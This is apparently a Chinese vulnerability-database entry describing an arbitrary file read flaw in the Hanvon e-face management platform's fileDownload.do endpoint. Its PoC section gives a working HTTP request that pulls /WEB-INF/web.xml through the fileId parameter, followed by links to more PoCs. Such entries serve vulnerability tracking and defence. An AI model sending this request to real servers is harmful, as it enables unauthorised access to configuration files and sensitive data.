---
title: 汉王e脸通综合管理平台 fileDownload.do 任意文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: 汉王
product: 汉王e脸通综合管理平台
published: '2025-06-16'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9389.html
biupoc_url: https://poc.biu.life/ti/zN8OdxGqwqUfl6O0iMIfgdADuQB2WD9jjY4BZ8bxdl5qDxr9G2UV6yBzhEv-xSzSdlkF0pxJJR48fHlOSMI5iHjVrhu2_24Kn6isxAU7XmiSFBnfKc_EiH37MzPUZvDXeKL3
references:
- https://mrxn.net/jswz/hanvon-efacego-personnel-fileDownload-fileread.html
- https://www.ddpoc.com/DVB-2025-9389.html
- https://cn-sec.com/archives/4500266.html
- https://github.com/Stone-One-1/HanWang-Arbitrary-file-reading-poc
- https://cn-sec.com/archives/4148222.html
- https://mrxn.net/jswz/hanvon-efacego-resourceUpload-imgDownload-fileread.html
---

# 汉王e脸通综合管理平台 fileDownload.do 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zN8OdxGqwqUfl6O0iMIfgdADuQB2WD9jjY4BZ8bxdl5qDxr9G2UV6yBzhEv-xSzSdlkF0pxJJR48fHlOSMI5iHjVrhu2_24Kn6isxAU7XmiSFBnfKc_EiH37MzPUZvDXeKL3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：汉王e脸通综合管理平台
- **收录日期**：2025-06-16
- **PoC 状态**：Public

## 描述

汉王e脸通综合管理平台 fileDownload.do 存在任意文件读取漏洞，攻击者可以根据该漏洞获取大量敏感信息。

## PoC

```http
GET /manage/personnel/fileDownload.do?fileId=/WEB-INF/web.xml&recoToken=ZuZBOrvLG8M HTTP/1.1
```

独立文件：[`pocs/2025/2025_汉王e脸通综合管理平台-filedownload-do-任意文件读取漏洞.http`](../../pocs/2025/2025_汉王e脸通综合管理平台-filedownload-do-任意文件读取漏洞.http)


## 参考链接

- https://mrxn.net/jswz/hanvon-efacego-personnel-fileDownload-fileread.html
- https://www.ddpoc.com/DVB-2025-9389.html
- https://cn-sec.com/archives/4500266.html
- https://github.com/Stone-One-1/HanWang-Arbitrary-file-reading-poc
- https://cn-sec.com/archives/4148222.html
- https://mrxn.net/jswz/hanvon-efacego-resourceUpload-imgDownload-fileread.html
